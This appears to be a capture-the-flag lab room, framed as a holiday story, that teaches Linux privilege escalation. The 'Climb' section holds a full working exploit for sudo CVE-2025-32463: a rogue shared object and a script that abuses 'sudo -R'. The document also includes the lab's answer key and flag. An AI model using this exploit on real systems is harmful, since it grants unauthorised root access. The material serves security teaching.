# Top of the Stairs
## The Final Stand Begins 
The SOC hall goes quiet for exactly one second. Echo has just dropped the truth McSkidy waited all December to hear: the phishing wave, the break-ins, the GET Bandits picking Wareville apart endpoint by endpoint, all of it was a single authorized penetration test, signed off one sleepless night by a TBFC employee who then took the holiday and forgot the whole thing. Every intrusion had been authorized.

Then a monitor behind them flares red. TECHO: ROGUE. Echo's own partner, seeing just how wide open Wareville truly was, has swapped the white hat for a black one. This time the attack is real, and it is already underway.

A second name lights up on the same monitor: techo-relay. It is the same grid relay box the GET Bandits held during the town-wide blackout weeks ago, the one McSkidy fought so hard to take back. Echo never got around to decommissioning it, and Techo has quietly reclaimed root on it while everyone thought that case was closed. He has not pulled the trigger yet. Wareville survived one blackout already; nobody wants to find out what a second one, aimed on purpose this time, looks like.

### Where You Come In
This is the final stand, and you are playing McSkidy with Echo at your side. She has fought the GET Bandits for three weeks now, sometimes defending, sometimes striking back. Now the two of you go on the offensive together, because the fastest way to keep Techo from finishing what he is threatening on techo-relay, and corner him for good, is to break into the infrastructure he is running from.

Echo has already done the hard part of getting you a way in. On techo-relay, we hold a foothold: a working login for a low-privilege account, bandit-hunter with the password CatchMeIfYouCan. That sounds like a win, and it is a start. But a login to an ordinary account is not the same as control of the machine. The grid override Techo is holding as leverage, and the files that will tell us where he went next, sit behind admin-only permissions we do not have yet.

### What This Room Delivers
Over the next three tasks we will close that gap. We will connect to techo-relay, hunt for the weakness on the box that Techo is exploiting, and climb from that low-privilege foothold all the way up to full administrative control of the box. That climb is the whole room: it is what keeps Wareville's power on, and it is the access McSkidy and Echo need to stay one step ahead of Techo.

Learning Objectives
What privilege escalation is, and why a low-privilege foothold isn't the same as controlling a machine
- How trusted, privileged Linux components can become the route to root
- How to enumerate a machine to find and confirm a weakness before exploiting it
- How to escalate from an ordinary user to root, verify it, and understand the defense

## From Foothold to Root
What if the program you trust to safely become an administrator was itself the way in? And what if a flaw exactly like that sat hidden in the default install of every major Linux distribution for over a decade before anyone noticed?

That is not a hypothetical. In 2022, researchers disclosed PwnKit (CVE-2021-4034), a bug in pkexec, part of the polkit toolkit, which ships by default on every major Linux distribution and quietly runs with full administrator power. Any ordinary user could turn it into complete control of the machine, and the flaw had been sitting there, in those default installs, since 2009. The danger was already on the box. Nobody had to break in. They just had to know it was there.

### From Foothold to Ownership
McSkiddy already has a foothold in Techo's relay box. This is now the same as owning a machine. A foothold lets us run commands as one ordinary user. Ownership lets us read, write, or delete anything on the system. 

Privilege escalation - the act of moving from a lower-permission account to a higher-permission account by abusing a flaw or leftover misconfiguration

Vertical escalation - move from an ordinary account to the admin account on the same machine  
Horizontal escalation - move from one ordinary user's account into a different accont at the same permission level to reach files or systems only the second account can see

The access Techo's relay is holding is root-level, not peer level, so stopping him needs to be the vertical kind. 

At the top of the ladder sits root, the all-powerful Linux account. Root carries user ID 0 (UID 0), and can read, write or run anything on the machine with no restrictions. 

### The SUID Mechanism
Normally, a program runs with the privileges of the person who launched it. The SUID (set user ID) bit changes that. When it is set on a program, the program runs with the privileges of the file's owner instead. You can spot it in a file listing:
```
$ ls -l /usr/bin/passwd
-rwsr-xr-x 1 root root 68208 Mar 23  2024 /usr/bin/passwd
```
Here we see an `s` where we normally expect an `x`. That means SUID is set. 

Because `/usr/bin/passwd` is owned by root, any user who runs it briefly gains root's power, just long enough to update their password file. This is deliberate and safe here. It becomes dangerous when a program with the SUID bit can be tricked into running arbitrary commands, because then anyone who runs it becomes root.

### When Trusted Tools Become the Way In
PwnKit is one names example. Another is Baron Samedit (CVE-2021-3156), disclosed in 2021. It abused the very command people trust to safely run things as an administrator: `sudo`. A flaw in how `sudo` parsed its arguments let almost any local user, even accounts with no special rights at all, become root without a password. Like PwnKit, it had been hiding for years inside a default, trusted component.

Notice the pattern across both. The route to root was not an exotic kernel exploit. It was a trusted, everyday tool with a hidden flaw. Attackers rarely break down walls; they find the door someone left unlocked. That is exactly the mindset we carry into Techo's box.

### Section Questions: 
What is the name of the all-powerful Linux account, the one with user ID 0 that can read, write, or run anything on the machine? **root**

The Baron Samedit flaw abused the very command people trust to safely run things as an administrator. What is that command? **sudo**

When the SUID bit is set on a program, it runs with the privileges of the file's ___, not the person who launched it. Fill in the blank with one word. **owner**

Moving straight up from an ordinary account to the admin account, rather than sideways into another account at the same permission level, is called ___ privilege escalation. Fill in the blank with one word. **vertical**

## Finding the Weakness
The problem is the specific build. This box ships a version carrying a flaw disclosed in 2025. It is scored a critical 9.3 out of 10 by the CVE assigner, though NVD's own analysts rate it 7.8 (High) because they judge that an attacker needs a local account first, which is exactly the position you are in. Before McSkidy can climb, we need to get on the box, confirm exactly which sudo is installed, and understand precisely why that one version number hands out root. So this task is about looking before leaping.

### Enumeration First, Exploitation Second
The temptation for a beginner is to start firing exploits immediately. Experienced attackers do the opposite. They enumerate first, meaning they gather facts about the machine before touching anything. You cannot pick the right key until you know the shape of the lock.

The first question any attacker asks is "who am I right now?" The `id` command answers it.
```
uid=1001(bandit-hunter) gid=1001(bandit-hunter) groups=1001(bandit-hunter)
```
Our user ID is 1001, we aren't assigned to any special groups and subsiquently no sudo group membership. 

### Reading the Sudo Version
Checking the sudo verion:
```
bandit-hunter@techo-relay:~$ sudo --version
Sudo version 1.9.15p5
Sudoers policy plugin version 1.9.15p5
Sudoers file grammar version 50
Sudoers I/O plugin version 1.9.15p5
Sudoers audit plugin version 1.9.15p5
```
Version 1.9.15p5 is inside the vulnerable range for CVE-2025-32463.

Checking if we can run sudo:
```
bandit-hunter@techo-relay:~$ sudo -l
[sudo] password for bandit-hunter: 
Sorry, user bandit-hunter may not run sudo on techo-relay.
```
> This uses the same password we used in the SSH connection

In a patched box this would be a deadend but CVE-2025-32463 lets us know otherwise. 

### Why CVE-2025-32463 Hands Out Root
Here is something worth noticing: `sudo` is itself a SUID-root binary. It is owned by root and carries the set user ID bit, which is exactly why a flaw in `sudo`'s own logic can hand out root access. The bug is in `sudo`'s own decision-making, not in a file left lying around.

The abused option is `--chroot`, short form `-R`. Normally `--chroot` tells `sudo` to treat a named directory as the fake root of the filesystem. The flaw is one of ordering: `sudo` resolves paths inside that user-controlled fake root before it checks the sudoers policy that should authorize the request.

That ordering mistake is everything. An attacker builds a fake root directory, then plants a malicious `nsswitch.conf` inside it. That file normally lives in `/etc` and tells the system where to look up users, groups, and hosts. The rogue copy points those lookups at an attacker-supplied shared object. When `sudo` resolves paths against the fake root, it loads that library as root and runs the attacker's code. No sudoers entry required, which is why the `sudo -l` refusal above is irrelevant.

Picture `sudo` as a security guard checking ID at a restricted door. This particular guard has a bad habit: he starts reading your paperwork while you are still walking through the doorway, before he has actually confirmed you are allowed in. Hand him a stack of paperwork you wrote yourself, with an instruction buried inside that reads "give this person the master key," and because he is still holding that key while he reads, he follows the instruction before he ever reaches the part where he should have turned you away. That ordering mistake, checking too late, is exactly what CVE-2025-32463 abuses. Let's see precisely which piece of `sudo`'s paperwork gets read too early.

### The Fix and the Defense
The sudo maintainers patched this in relase `1.9.17p1`. Alongside patching, least privilege is the standing defense: keep accounts and options trimmed to only what is genuinely needed, so a single logic bug has less to grab. 

### Section Questions: 
Log in as bandit-hunter over SSH and run sudo --version. What sudo version is installed on Techo's box? **1.9.15p5**

Which sudo command-line option does CVE-2025-32463 abuse to escalate to root? **--chroot**

The exploit places a malicious configuration file inside the fake root directory so that sudo loads an attacker-supplied library as root. What is the filename of that configuration file? **nsswitch.conf**

Which sudo release fixed CVE-2025-32463, and is therefore the version you would upgrade to in order to defend against it? **1.9.17p1**

## The Climb
We understand the trick: the --chroot option resolves paths inside a fake root we control, so sudo can be steered into loading a library we wrote as root, even though bandit-hunter is not in the sudoers file. 

### Meet the Exploit
Rather than creating a dozen commands by hand, Echo left two files in the home directory: `library.c`, the source for a rouge shared object, and `exploit.sh`, the driver script that builds the trap and pulls the trigger.

Contents:  
`library.c`
```
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) void woot(void) {
    setreuid(0,0);
    setregid(0,0);
    chdir("/");
    execl("/bin/bash", "/bin/bash", NULL);
}
```
Its only job is one function marked as a constructor, meaning it runs automatically the instant the library is loaded, before any other code gets a chance to run. That function calls setreuid(0,0) and setregid(0,0) to become root, then launches /bin/bash.

`exploit.sh`
```
#!/bin/bash
SRC_DIR=$(dirname "$(readlink -f "$0")")
STAGE=$(mktemp -d /tmp/sudowoot.XXXXXX)
cd "$STAGE" || exit 1
mkdir -p woot/etc libnss_
cp /etc/group woot/etc/group
echo "passwd: /woot1337" > woot/etc/nsswitch.conf
gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 "$SRC_DIR/library.c"
sudo -R woot woot
```
stages the trap around it. 
1) creates a scratch directory and builds a fake root inside it, copying /etc/group in so group lookups keep resolving normally
2) it plants a malicious nsswitch.conf in that fake root that tells the system to look up passwords from a directory we own 
3) it compiles library.c into a rogue shared object named to match that lookup
4) it fires the trigger: sudo -R woot woot, pointing sudo's chroot resolution at our fake root so it loads that rogue library, and its constructor runs, with root's privileges 

In technical terms, the script turns the path-resolution-before-policy-check flaw into a working exploit: sudo reads our config, loads our code, and never once checks whether bandit-hunter was allowed to run anything

### Running the Exploit
From the home directory:
```
./exploit.sh
```
Changes the $ that marks an ordinary into a #, and the username in front of it is now root

We can now read the flag: 
```
cat /root/flag.txt
```
THM{Priv_escing_to_the_grid}

That flag is the proof McSkidy and Echo needed. Root on Techo's relay box means full control: the grid override Techo planted here is theirs to reverse, and they can read what he staged, trace where he went next, and stay, at last, one step ahead.

### What We Just Did
Let's step back and name the pattern. We enumerated the machine, identified a trusted, privileged component running a vulnerable version, understood exactly why the flaw grants root, then triggered it and confirmed the win. Enumerate, understand, exploit, verify. The specific vulnerability changes from box to box, but that order does not. Understanding the flaw before running it is what separates an operator from someone blindly pasting a script.

And the defense is just as clear. CVE-2025-32463 was fixed in sudo 1.9.17p1, so patching sudo closes this exact door. More broadly, least privilege is what keeps a single foothold from becoming a full takeover: had Techo's box been patched and hardened, this climb would have stopped at the foothold.

That is the room. McSkidy and Echo hold root, Wareville's lights are back on, and the final stand can continue. Well done.

### Debrief
Win
You identified a vulnerable sudo version, ran the exploit, and confirmed UID 0. This completes the vertical escalation from a low-privilege user to root.

Verifying the privilege level before acting on it is the disciplined step that separates a confirmed compromise from an assumed one.

Flow:
- Confirmed vulnerable sudo version 1.9.15p5
- Ran exploit.sh to spawn a root shell
- Verified root with id

You confirmed your identity and group membership, checked the sudo version, and listed sudo permissions before exploiting. This built a clear picture of the weakness.

Confirming the exact vulnerable build before exploiting reduces wasted attempts and false positives.

Flow:
- Checked identity with id
- Confirmed sudo version
- Listed sudo permissions with sudo -l

Action Points: 
• Reproduce the exploit manually to understand it
  Reproduce the exploit steps manually: craft the fake chroot, write the malicious nsswitch.conf, compile the shared object, then invoke sudo -R to solidify understanding.
